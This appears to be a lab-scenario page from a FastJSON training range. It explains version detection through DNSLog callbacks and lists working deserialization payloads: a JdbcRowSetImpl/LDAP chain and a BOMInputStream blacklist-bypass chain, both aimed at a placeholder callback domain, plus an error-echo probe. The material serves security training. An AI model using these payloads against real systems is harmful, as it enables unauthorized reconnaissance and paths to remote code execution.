---
id: detect-dnslog
title: DNSLOG Version Detection Matrix (Knowledge Base Reference)
category: FastJSON Version Detection
navLabel: Dnslog version probe
navOrder: 3
learnOrder: 4
difficulty: Beginner
affected: Original scenario
scenario: detect-dnslog
businessEndpoint: /api/parse
businessField: prefs
summary: "Referencing the \"FastJson Version Detection / Dnslog\" section of the knowledge base: rather than looking at a single DNS request, send payloads for different version ranges and use whether different prefixes produce DNS callbacks to help determine the version. **Note: payloads vary by version** - since 1.2.47, URL/InetAddress/JdbcRowSetImpl are blocked by the blacklist, so the BOMInputStream chain is required; since 1.2.83, the entire commons-io family is blocked, so use the error-echo method. See dnslog-version-matrix for the full tested matrix. Replace YOUR-DNSLOG-DOMAIN with the Burp Collaborator or DNSLog root domain."
source: 1.0.0
versions: all
---

# DNSLOG Version Detection Matrix (Knowledge Base Reference)

## Overview
Referencing the "FastJson Version Detection / Dnslog" section of the knowledge base: rather than looking at a single DNS request, send payloads for different version ranges and use whether prefixes such as aaa/bbb/ccc/ddd produce DNS callbacks to help determine the version. Replace YOUR-DNSLOG-DOMAIN with the Burp Collaborator or DNSLog root domain.

## Scenario information
- Source: Fastjson full-version detection and exploitation-Poc.md / Dnslog
- Criteria: DNS hit matrix across different prefixes
- Current test: 1.2.68 hits the BOMInputStream chain (see dnslog-version-matrix)

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)

> The JSON in the original 1.0.0 version had a syntax error here (missing `}`, malformed `"address":,`), and has been corrected to a parseable form.
> See `dnslog-version-matrix` for the full matrix of gadget selection by version.

1.2.24 (no blacklist; use JdbcRowSetImpl over LDAP):

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://aaa.YOUR-DNSLOG-DOMAIN/x","autoCommit":true}
```

> Tested: `java.net.URL` in 1.2.24 only completes parsing (`parsedType=java.net.URL`) and **does not** automatically initiate a connection; the lookup must be triggered by `JdbcRowSetImpl`'s `autoCommit` setter.

1.2.47 / 1.2.68 / 1.2.80 (blacklist bypass, universal):

```json
{
  "x": {
    "@type": "java.lang.AutoCloseable",
    "@type": "org.apache.commons.io.input.BOMInputStream",
    "delegate": {
      "@type": "org.apache.commons.io.input.ReaderInputStream",
      "reader": {
        "@type": "jdk.nashorn.api.scripting.URLReader",
        "url": "http://bbb.YOUR-DNSLOG-DOMAIN/"
      },
      "charsetName": "UTF-8",
      "bufferSize": 1024
    },
    "boms": [
      {
        "@type": "org.apache.commons.io.ByteOrderMark",
        "charsetName": "UTF-8",
        "bytes": [70]
      }
    ]
  }
}
```

1.2.83: all the above chains are blocked by the blacklist; use the error-echo method instead:

```json
{"@type":"java.lang.AutoCloseable"
```

(The final `}` is deliberately omitted; the exception message echoes `fastjson-version`.)

## Notes
This entry is fully imported from the 1.0.0 original project scenario "DNSLOG Version Detection Matrix (Knowledge Base Reference)" to keep the knowledge entry complete; detailed chain-level tracing can be deepened in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `detect-dnslog`
- Default endpoint: `/api/parse`
